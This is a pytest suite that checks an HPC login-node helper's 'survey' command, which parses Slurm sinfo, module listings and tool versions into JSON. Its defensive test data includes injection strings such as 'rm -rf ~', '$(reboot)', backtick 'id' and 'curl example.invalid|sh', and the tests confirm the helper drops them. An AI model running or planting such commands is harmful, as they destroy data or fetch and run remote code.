"""The ``survey`` verb of the login-node helper (ADR-141 D-2).

Each test runs the real helper as the server runs it (``python3 -I helper
survey <root>``). PATH holds one directory only: a fake ``sinfo``, the fake
tools a test plants, and a link to the real ``bash``. The login shell reads a
``.bash_profile`` in a scratch HOME that defines (or removes) the ``module``
function, so the helper's fixed command string runs unchanged.
"""

from __future__ import annotations

import importlib.util
import json
import os
import shutil
import socket
import subprocess
import sys
from pathlib import Path

import pytest

HELPER = Path(__file__).resolve().parents[1] / "deploy" / "_common" / "umrs_step_helper.py"
SECRET = "sk-umrs-survey-secret-0123456789"

FAKE_SINFO = """#!/bin/sh
if [ "$1" = "--version" ]; then
  /bin/cat "$FAKE_SITE/sinfo_version"
else
  printf '%s\\n' "$*" > "$FAKE_SITE/sinfo_args"
  /bin/cat "$FAKE_SITE/sinfo_rows"
fi
"""

#: Both module systems print on stderr.
MODULE_PROFILE = """module() {
  if [ "$1" = "--version" ]; then
    /bin/cat "$FAKE_SITE/module_version" >&2
  else
    printf '%s\\n' "$*" > "$FAKE_SITE/module_args"
    /bin/cat "$FAKE_SITE/module_avail" >&2
  fi
}
"""

ROWS = (
    "gpu|up|2-00:00:00|01:00:00|4|64|512000|gpu:a100:4|avx512,ib\n"
    "cpu|up|infinite|n/a|16|48|192000|(null)|avx2\n"
)
AVAIL = "/opt/modulefiles:\ngcc/12.2.0(default)\nopenmpi/4.1.5\n"
LMOD_VERSION = "\nModules based on Lua: Version 8.7.32  2023-08-28 12:42 -05:00\n"


def _load_helper():
    spec = importlib.util.spec_from_file_location("umrs_step_helper_survey", HELPER)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


helper = _load_helper()


class Site:
    """A fake login node: what its sinfo, module function and tools print."""

    def __init__(self, tmp_path: Path) -> None:
        self.state = tmp_path / "site"
        self.bin = tmp_path / "bin"
        self.home = tmp_path / "home" / "svc-account"
        self.root = tmp_path / "work" / "steps"
        for path in (self.state, self.bin, self.home):
            path.mkdir(parents=True)
        (self.bin / "bash").symlink_to(shutil.which("bash"))
        self.script("sinfo", FAKE_SINFO)
        self.sinfo()
        self.modules()

    def script(self, name: str, text: str) -> None:
        (self.bin / name).write_text(text)
        (self.bin / name).chmod(0o755)

    def tool(self, name: str, out: str, rc: int = 0) -> None:
        (self.state / f"{name}.out").write_text(out)
        self.script(name, f'#!/bin/sh\n/bin/cat "$FAKE_SITE/{name}.out"\nexit {rc}\n')

    def sinfo(self, rows: str = ROWS, version: str = "slurm 23.02.6\n") -> None:
        (self.state / "sinfo_rows").write_text(rows)
        (self.state / "sinfo_version").write_text(version)

    def modules(self, avail: str = AVAIL, version: str = LMOD_VERSION) -> None:
        (self.state / "module_avail").write_text(avail)
        (self.state / "module_version").write_text(version)
        (self.home / ".bash_profile").write_text(MODULE_PROFILE)

    def no_modules(self) -> None:
        (self.home / ".bash_profile").write_text("unset -f module 2>/dev/null\n")

    def run(self, *args: str) -> subprocess.CompletedProcess:
        env = {
            "PATH": str(self.bin),
            "HOME": str(self.home),
            "FAKE_SITE": str(self.state),
            "UMRS_FAKE_API_TOKEN": SECRET,
        }
        return subprocess.run(
            [sys.executable, "-I", str(HELPER), "survey", *args],
            capture_output=True,
            timeout=120,
            check=False,
            env=env,
        )

    def survey(self) -> tuple[dict, str]:
        proc = self.run(str(self.root))
        assert proc.returncode == 0, proc.stderr
        text = proc.stdout.decode()
        assert text.count("\n") == 1
        return json.loads(text), text


@pytest.fixture
def site(tmp_path: Path) -> Site:
    return Site(tmp_path)


# ── the answer ───────────────────────────────────────────────────────────────


def test_the_answer_has_the_contract_shape(site):
    site.tool("gcc", "gcc (GCC) 12.2.0\nCopyright (C) 2022 Free Software Foundation\n")
    site.tool("mpirun", "mpirun (Open MPI) 4.1.5\n")
    site.tool("apptainer", "apptainer version 1.2.5\n")
    site.tool("cmake", "cmake version 3.26.5\n")
    answer, text = site.survey()
    filesystems = answer.pop("filesystems")
    assert answer == {
        "format": 1,
        "collector": "slurm-login/1",
        "scheduler": {"kind": "slurm", "version": "23.02.6"},
        "partitions": [
            {
                "name": "gpu",
                "available": True,
                "max_time": "2-00:00:00",
                "default_time": "01:00:00",
                "node_groups": [
                    {
                        "nodes": 4,
                        "cpus": 64,
                        "memory_mb": 512000,
                        "gres": ["gpu:a100:4"],
                        "features": ["avx512", "ib"],
                    }
                ],
            },
            {
                "name": "cpu",
                "available": True,
                "max_time": "infinite",
                "default_time": "",
                "node_groups": [
                    {"nodes": 16, "cpus": 48, "memory_mb": 192000, "gres": [], "features": ["avx2"]}
                ],
            },
        ],
        "modules": {"system": "lmod", "names": ["gcc/12.2.0", "openmpi/4.1.5"], "dropped": 0},
        "tools": [
            {"name": "gcc", "kind": "compiler", "version": "gcc (GCC) 12.2.0"},
            {"name": "mpirun", "kind": "mpi", "version": "mpirun (Open MPI) 4.1.5"},
            {"name": "apptainer", "kind": "runtime", "version": "apptainer version 1.2.5"},
            {"name": "cmake", "kind": "build", "version": "cmake version 3.26.5"},
        ],
        "dropped_rows": 0,
        "errors": [],
    }
    assert [sorted(entry) for entry in filesystems] == [
        ["free_bytes", "role", "total_bytes", "type"]
    ]
    assert filesystems[0]["role"] == "workdir_root"
    assert helper.FS_TYPE_RE.fullmatch(filesystems[0]["type"])
    assert 0 < filesystems[0]["free_bytes"] <= filesystems[0]["total_bytes"]
    assert text == json.dumps(json.loads(text), sort_keys=True) + "\n"


def test_the_commands_are_the_fixed_ones(site):
    site.survey()
    assert (site.state / "sinfo_args").read_text() == "-h -a -o %R|%a|%l|%L|%D|%c|%m|%G|%f\n"
    assert (site.state / "module_args").read_text() == "-t avail\n"


def test_the_rows_of_one_partition_become_its_node_groups(site):
    site.sinfo(
        "gpu|up|1-00:00:00|01:00:00|4|64|512000|gpu:a100:4|ib\n"
        "cpu|down|12:00:00|30:00|8|48|192000|(null)|(null)\n"
        "gpu|up|1-00:00:00|01:00:00|2|128|1024000|gpu:h100:8|ib,nvme\n"
    )
    partitions = site.survey()[0]["partitions"]
    assert [(p["name"], p["available"], len(p["node_groups"])) for p in partitions] == [
        ("gpu", True, 2),
        ("cpu", False, 1),
    ]
    assert [g["gres"] for g in partitions[0]["node_groups"]] == [["gpu:a100:4"], ["gpu:h100:8"]]
    assert [g["nodes"] for g in partitions[0]["node_groups"]] == [4, 2]


def test_odd_sinfo_values_are_read(site):
    site.sinfo("mix|up|infinite|N/A|12+|64+|256000+|gpu:a100:2(S:0-1),gpu:t4:1|none\n")
    answer, _text = site.survey()
    assert answer["dropped_rows"] == 0
    assert answer["partitions"] == [
        {
            "name": "mix",
            "available": True,
            "max_time": "infinite",
            "default_time": "",
            "node_groups": [
                {
                    "nodes": 12,
                    "cpus": 64,
                    "memory_mb": 256000,
                    "gres": ["gpu:a100:2", "gpu:t4:1"],
                    "features": [],
                }
            ],
        }
    ]


def test_a_row_that_does_not_parse_is_dropped_and_counted(site):
    site.sinfo(
        "gpu|up|1-00:00:00|01:00:00|4|64|512000|gpu:a100:4|ib\n"
        "sinfo: error: something else\n"
        "odd|up|1-00:00:00|01:00:00|many|64|512000|(null)|ib\n"
        "odd|sideways|1-00:00:00|01:00:00|4|64|512000|(null)|ib\n"
    )
    answer, _text = site.survey()
    assert [p["name"] for p in answer["partitions"]] == ["gpu"]
    assert (answer["dropped_rows"], answer["errors"]) == (3, [])


HOSTILE_ROWS = [
    "gpu;rm -rf ~|up|1:00:00|1:00:00|4|64|1000|(null)|ib",
    "$(reboot)|up|1:00:00|1:00:00|4|64|1000|(null)|ib",
    f"{'p' * 65}|up|1:00:00|1:00:00|4|64|1000|(null)|ib",
    "gpu|up|1:00:00\x1b[31m|1:00:00|4|64|1000|(null)|ib",
    "gpu|up|1:00:00|1:00:00|4|64|1000|gpu:`id`:1|ib",
    "gpu|up|1:00:00|1:00:00|4|64|1000|(null)|ib,<script>",
    "gpu|up|1:00:00|1:00:00|4|64|1000|(null)|caf\u00e9",
    "gpu|up|1:00:00|1:00:00|-4|64|1000|(null)|ib",
]


@pytest.mark.parametrize("row", HOSTILE_ROWS)
def test_a_hostile_sinfo_field_drops_its_row(site, row):
    site.sinfo(f"{row}\nok|up|1:00:00|1:00:00|1|2|3|(null)|ib\n")
    answer, text = site.survey()
    assert [p["name"] for p in answer["partitions"]] == ["ok"]
    assert answer["dropped_rows"] == 1
    for fragment in ("rm -rf", "reboot", "ppppp", "\\u001b", "`", "script", "caf"):
        assert fragment not in text


@pytest.mark.parametrize(
    "version", ["slurm 23.02.6; id\n", "slurm <b>\n", f"slurm {'9' * 33}\n", "slurm \x07\n", "\n"]
)
def test_a_scheduler_version_outside_the_charset_is_left_empty(site, version):
    site.sinfo(version=version)
    answer, text = site.survey()
    assert answer["scheduler"] == {"kind": "slurm", "version": ""}
    assert answer["errors"] == [] and answer["dropped_rows"] == 1
    assert "id" not in text.replace("width", "") and "999" not in text


@pytest.mark.parametrize(
    "line",
    [
        "gcc (GCC) <9.8.7>",
        "gcc `id`",
        "gcc \x1b[1m9.8.7",
        "gcc 9.8.7 at /opt/site/gcc/bin/gcc",
        "gcc " + "1" * 120,
        "gcc 9.8.7 \u00e9dition",
    ],
)
def test_a_tool_version_outside_the_charset_is_left_empty(site, line):
    site.tool("gcc", line + "\n")
    answer, text = site.survey()
    assert answer["tools"] == [{"name": "gcc", "kind": "compiler", "version": ""}]
    assert "9.8.7" not in text and "1111" not in text and "opt" not in text


def test_a_tool_that_fails_is_named_without_a_version(site):
    site.tool("icx", "icx: error: no licence\n", rc=1)
    site.tool("nvc", "\nnvc 23.7-0 64-bit target on x86-64 Linux -tp zen3\n")
    assert site.survey()[0]["tools"] == [
        {"name": "icx", "kind": "compiler", "version": ""},
        {
            "name": "nvc",
            "kind": "compiler",
            "version": "nvc 23.7-0 64-bit target on x86-64 Linux -tp zen3",
        },
    ]


def test_only_the_named_tools_are_looked_for(site):
    site.tool("rustc", "rustc 1.75.0\n")
    site.tool("python3", "Python 3.9.18\n")
    assert site.survey()[0]["tools"] == [
        {"name": "python3", "kind": "build", "version": "Python 3.9.18"}
    ]


# ── modules ──────────────────────────────────────────────────────────────────


def test_module_names_lose_their_marks_and_headers(site):
    site.modules(
        "/opt/modulefiles:\n"
        "gcc/12.2.0(default)\n"
        "gcc/13.1.0 (D)\n"
        "intel/2023.2 <L>\n"
        "cuda/\n"
        "/usr/share/modulefiles/Core:\n"
        "gcc/12.2.0\n",
        version="Modules Release 5.3.0 (2023-05-14)\n",
    )
    answer, _text = site.survey()
    assert answer["modules"] == {
        "system": "tcl",
        "names": ["cuda", "gcc/12.2.0", "gcc/13.1.0", "intel/2023.2"],
        "dropped": 0,
    }
    assert answer["dropped_rows"] == 0


def test_a_hostile_module_name_is_dropped_and_counted(site):
    site.modules(
        "gcc/12.2.0\n"
        "/opt/secret/place\n"
        "evil;curl example.invalid|sh\n"
        f"{'m' * 121}\n"
        "bell\x07/1.0\n"
        "tag/<b>1.0</b>\n"
    )
    answer, text = site.survey()
    assert answer["modules"]["names"] == ["gcc/12.2.0"]
    assert (answer["modules"]["dropped"], answer["dropped_rows"]) == (0, 5)
    for fragment in ("secret", "curl", "mmmmm", "bell", "tag"):
        assert fragment not in text


def test_module_names_over_the_cap_are_counted(site):
    site.modules("".join(f"pkg{i:05d}/1.0\n" for i in range(helper.MAX_MODULES + 5)))
    modules = site.survey()[0]["modules"]
    assert (len(modules["names"]), modules["dropped"]) == (helper.MAX_MODULES, 5)
    assert modules["names"][-1] == f"pkg{helper.MAX_MODULES - 1:05d}/1.0"


def test_a_login_shell_without_modules_answers_none(site):
    site.no_modules()
    answer, _text = site.survey()
    assert answer["modules"] == {"system": "none", "names": [], "dropped": 0}
    assert answer["errors"] == []


def test_what_the_login_profile_prints_is_not_a_module(site):
    profile = site.home / ".bash_profile"
    profile.write_text("echo 'motd/2026 welcome'\necho motd/1.0\n" + profile.read_text())
    answer, _text = site.survey()
    assert answer["modules"]["names"] == ["gcc/12.2.0", "openmpi/4.1.5"]
    assert answer["dropped_rows"] == 0


@pytest.mark.parametrize(
    ("lines", "system"),
    [
        (["Modules based on Lua: Version 8.7.32  2023-08-28"], "lmod"),
        (["Lmod 8.7"], "lmod"),
        (["Modules Release 5.3.0 (2023-05-14)"], "tcl"),
        (["VERSION=3.2.10", "DATE=2012-12-21"], "tcl"),
        (["something else"], "unknown"),
        ([], "unknown"),
    ],
)
def test_the_module_system_is_read_from_its_version_text(lines, system):
    assert helper._module_system(lines) == system


# ── a part that cannot be measured ───────────────────────────────────────────


def test_without_sinfo_the_survey_still_answers(site):
    (site.bin / "sinfo").unlink()
    site.tool("gcc", "gcc (GCC) 12.2.0\n")
    answer, _text = site.survey()
    assert answer["errors"] == ["scheduler", "partitions"]
    assert answer["scheduler"] == {"kind": "slurm", "version": ""}
    assert answer["partitions"] == []
    assert answer["modules"]["names"] == ["gcc/12.2.0", "openmpi/4.1.5"]
    assert [tool["name"] for tool in answer["tools"]] == ["gcc"]
    assert len(answer["filesystems"]) == 1


def test_a_failing_sinfo_and_a_missing_shell_are_named_in_errors(site):
    site.script("sinfo", "#!/bin/sh\nexit 1\n")
    (site.bin / "bash").unlink()
    answer, _text = site.survey()
    assert answer["errors"] == ["scheduler", "partitions", "modules"]
    assert answer["modules"] == {"system": "unknown", "names": [], "dropped": 0}


# ── what the answer never carries ────────────────────────────────────────────


def test_the_answer_carries_no_path_no_hostname_and_no_environment_value(site, tmp_path):
    for name in ("gcc", "mpicc", "podman", "make"):
        site.tool(name, f"{name} 1.0\n")
    _answer, text = site.survey()
    assert SECRET not in text
    for path in (site.home, site.root, site.bin, tmp_path, Path(os.path.realpath(tmp_path))):
        assert str(path) not in text
    assert "svc-account" not in text and "/" not in text.replace("/1", "").replace("/4", "")
    host = socket.gethostname()
    assert len(host) < 4 or host not in text
    assert "%N" not in helper.SINFO_FORMAT and "%n" not in helper.SINFO_FORMAT


# ── the command line ─────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "extra", [["id"], ["--command", "id"], ["--", "sh", "-c", "id"], ["--timeout=1"]]
)
def test_the_verb_takes_no_command_text(site, extra):
    proc = site.run(str(site.root), *extra)
    assert proc.returncode == helper.EXIT_USAGE and proc.stdout == b""


def test_the_verb_needs_its_root(site):
    assert site.run().returncode == helper.EXIT_USAGE


@pytest.mark.parametrize("bad_root", ["relative/steps", "/", "/tmp/../etc"])
def test_a_root_that_is_not_absolute_and_normalised_is_refused(site, bad_root):
    proc = site.run(bad_root)
    assert proc.returncode == helper.EXIT_REFUSED and proc.stdout == b""


# ── caps and the filesystem type (in process) ────────────────────────────────


def _row(name: str, cpus: int) -> str:
    return f"{name}|up|1:00:00|1:00:00|1|{cpus}|1000|(null)|ib\n"


def test_node_groups_and_partitions_over_their_caps_are_counted():
    tally = helper._SurveyTally()
    text = "".join(_row("big", cpus) for cpus in range(1, helper.MAX_NODE_GROUPS + 4))
    text += "".join(_row(f"p{i}", 1) for i in range(helper.MAX_PARTITIONS + 1))
    table = helper._partition_table(text, tally)
    assert len(table) == helper.MAX_PARTITIONS
    assert len(table[0]["node_groups"]) == helper.MAX_NODE_GROUPS
    assert tally.dropped_rows == 3 + 2


def test_gres_and_features_over_their_caps_are_cut():
    gres = ",".join(f"gpu:m{i}:1" for i in range(helper.MAX_GRES + 3))
    features = ",".join(f"f{i}" for i in range(helper.MAX_FEATURES + 3))
    _head, group = helper._partition_row(f"gpu|up|1:00:00|1:00:00|1|2|3|{gres}|{features}")
    assert len(group["gres"]) == helper.MAX_GRES
    assert len(group["features"]) == helper.MAX_FEATURES


MOUNTS = (
    "rootfs / rootfs rw 0 0\n"
    "/dev/sda1 / ext4 rw 0 0\n"
    "10.0.0.1@o2ib:/lvs0 /lvs0 lustre rw 0 0\n"
    "tmpfs /lvs0/scratch\\040space tmpfs rw 0 0\n"
    "server:/export /lvs0x nfs4 rw 0 0\n"
    "odd /odd BAD<type> rw 0 0\n"
)


@pytest.mark.parametrize(
    ("path", "kind"),
    [
        ("/lvs0/svc/steps", "lustre"),
        ("/lvs0", "lustre"),
        ("/lvs0/scratch space/steps", "tmpfs"),
        ("/lvs0x/steps", "nfs4"),
        ("/home/svc/steps", "ext4"),
        ("/odd/steps", "unknown"),
    ],
)
def test_the_filesystem_type_is_that_of_the_longest_mount_point(tmp_path, monkeypatch, path, kind):
    mounts = tmp_path / "mounts"
    mounts.write_text(MOUNTS)
    monkeypatch.setattr(helper, "PROC_MOUNTS", str(mounts))
    assert helper._fs_type(path) == kind


def test_an_unreadable_mount_table_gives_an_unknown_type(tmp_path, monkeypatch):
    monkeypatch.setattr(helper, "PROC_MOUNTS", str(tmp_path / "absent"))
    assert helper._fs_type("/lvs0/steps") == "unknown"


def test_a_root_that_does_not_exist_yet_reports_its_parent_filesystem(tmp_path, monkeypatch):
    monkeypatch.setattr(helper, "PROC_MOUNTS", str(tmp_path / "absent"))
    (entry,) = helper._survey_filesystems(str(tmp_path / "not" / "made" / "yet"))
    info = os.statvfs(tmp_path)
    assert entry["total_bytes"] == info.f_blocks * info.f_frsize
    assert (entry["role"], entry["type"]) == ("workdir_root", "unknown")
